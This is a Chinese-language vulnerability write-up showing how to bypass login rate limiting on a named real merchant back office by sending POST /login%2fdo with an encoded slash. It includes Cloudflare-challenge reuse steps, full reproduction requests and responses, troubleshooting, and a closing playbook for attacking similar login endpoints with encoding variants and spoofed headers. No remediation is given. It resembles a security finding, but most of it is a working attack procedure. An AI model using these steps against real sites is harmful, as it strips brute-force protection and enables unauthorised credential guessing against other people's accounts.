# mch 商户后台 /login/do 登录限频绕过（%2f 编码斜杠）

## 一句话
限频中间件用**原始未解码 URI** 匹配 `/login/` 前缀记数，路由层用**解码后路径**找控制器 →
`POST /login%2fdo` 完全跳过限频，仍真实执行 `LoginController::do`。

## 影响
- 限频（实测窗口 ~54 分钟、按**真实客户端源 IP** 计数）被旁路，可无节流地重复提交凭据。
- 削弱针对商户后台的口令强度验证防护（brute-force 前置门失效）。
- 边界：本条只证明「限频被跳过 + 请求进入登录处理器」。绕过态下错误凭据回
  `Login error. (1000)`，而正常态（未限频时）回 `Invalid email or password. (Er10)`，
  说明动作层可能另有独立的 IP 限频态，因此**不要把本条直接写成「可无限核验口令」**。

## 前置条件
1. 目标前置 Cloudflare Managed Challenge：需用真实浏览器过盾取得 `cf_clearance`（绑定出口 IP + UA），
   之后 curl 带同一 UA / 同出口直连复用。
2. 必须直连：`curl --noproxy '*'`（本机有系统代理/TUN 时走代理会拿到边缘页或改写响应 → 假阴性）。
   可用 `--resolve <host>:443:<CF 边缘 IP>` 锁定边缘。
3. 无需任何账号 / Cookie / Token。
4. 尽量 `--path-as-is`，避免 curl 在发出前把 `%2f` 归一化掉。

## 机制
```
POST /login/do     -> 中间件 uri="/login/do"     命中 "/login/" 前缀 -> 计数/429 -> 不进控制器
POST /login%2fdo   -> 中间件 uri="/login%2fdo"   不命中          -> 放行 -> nginx/框架解码 -> /login/do -> LoginController::do
```

## 复现（三发判据）

### 0) 基线：正常路径处于限频态
```http
POST /login/do HTTP/2
Host: mch.seagm.com
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Cookie: cf_clearance=<有效值>
Content-Type: application/x-www-form-urlencoded

username=zz_probe@example.invalid&password=zz_probe_123
```
期望：
```
HTTP/2 429
retry-after: 3262
{"code":-1,"message":"You have been rate limited."}
```

### 1) 编码斜杠路径（空体）—— 证明进入了登录处理器
```http
POST /login%2fdo HTTP/2
Host: mch.seagm.com
User-Agent: <同上>
Cookie: cf_clearance=<有效值>
Content-Type: application/x-www-form-urlencoded

（空体）
```
期望：
```
HTTP/2 200  (content-type: text/json, ~45B)
{"code":-1,"message":"Please enter username"}
```
判据要点：**既不是 429，也不是 ~43KB 的登录页**，而是控制器的业务 JSON。

### 2) 同刻带错误凭据 —— 到达业务校验层
```http
POST /login%2fdo HTTP/2
Host: mch.seagm.com
Content-Type: application/x-www-form-urlencoded

username=zz_probe@example.invalid&password=zz_probe_123
```
期望：
```
HTTP/2 200  (~43B)
{"code":-1,"message":"Login error. (1000)"}
```
同一秒内对 `/login/do` 发同一请求仍是 429 → 单变量对照成立（非缓存、非随机）。

## 阴性对照（用来排除「只是路由差异」的误判）
以下变体实测**全部仍 429（或 nginx 404）**，不构成绕过：
```
GET  /login/do
GET  /login/<任意随机段>
POST /Login/do            # 大小写
POST /login//do           # 双斜杠
POST /login/./do          # 点段
POST //login/do
POST /./login/do
POST /foo/../login/do
POST /login%252fdo        # 双重编码 -> nginx 404 / 555B
```
动作枚举旁证：`/login%2f<index|logout|check|captcha|forget|reset|register|2fa|…>`
一律 `200 / 5B "ERROR"`（控制器存在、动作不存在），只有 `/login%2fdo` 返回业务 JSON
⇒ 编码路径确实落在 LoginController 上，而非落到某个兜底路由。

## 失效 / 常见原因
| 现象 | 原因 |
|---|---|
| 编码路径也 429 | 该站点限频在 nginx/边缘层按解码后路径匹配，或目标已修；换 `/%2flogin/do`、`/login/%2fdo`、首段单字母编码等变体再试 |
| 编码路径返回 ~43KB 登录页 | 请求被归一化或落到兜底 HTML，**绕过不成立**，不要误报 |
| 全站 403 + `cf-mitigated: challenge` | `cf_clearance` 缺失/过期/出口 IP 或 UA 不匹配，需重新过盾 |
| 拿到的响应体像被改写 | 走了系统代理；`--noproxy '*'` 或 `--resolve` 直连 |
| `%252f` 404 | 双重编码不解码，正常现象 |

## 通用化（同型目标怎么打）
任何「限频/WAF/中间件按原始 request-line 前缀匹配，而框架按解码路径分发」的登录口都可套这个套路：
1. 先用正常路径打到 429，记录窗口与计数键（换 XFF/X-Real-IP/cookie 是否解除 → 判断键是源 IP 还是头）。
2. 依次试：`%2f`、`%2F`、`%252f`、`//`、`/./`、`/%2e/`、首段单字母百分号编码（`/%6cogin/do`）、`/%2flogin/do`。
3. 判据唯一：编码路径是否返回**业务响应**（业务 JSON / 业务错误码），而不是限频页或登录页。
4. 注意区分「限频被跳过」与「凭据校验无节流」——两者要分别取证，别把前者写成后者。
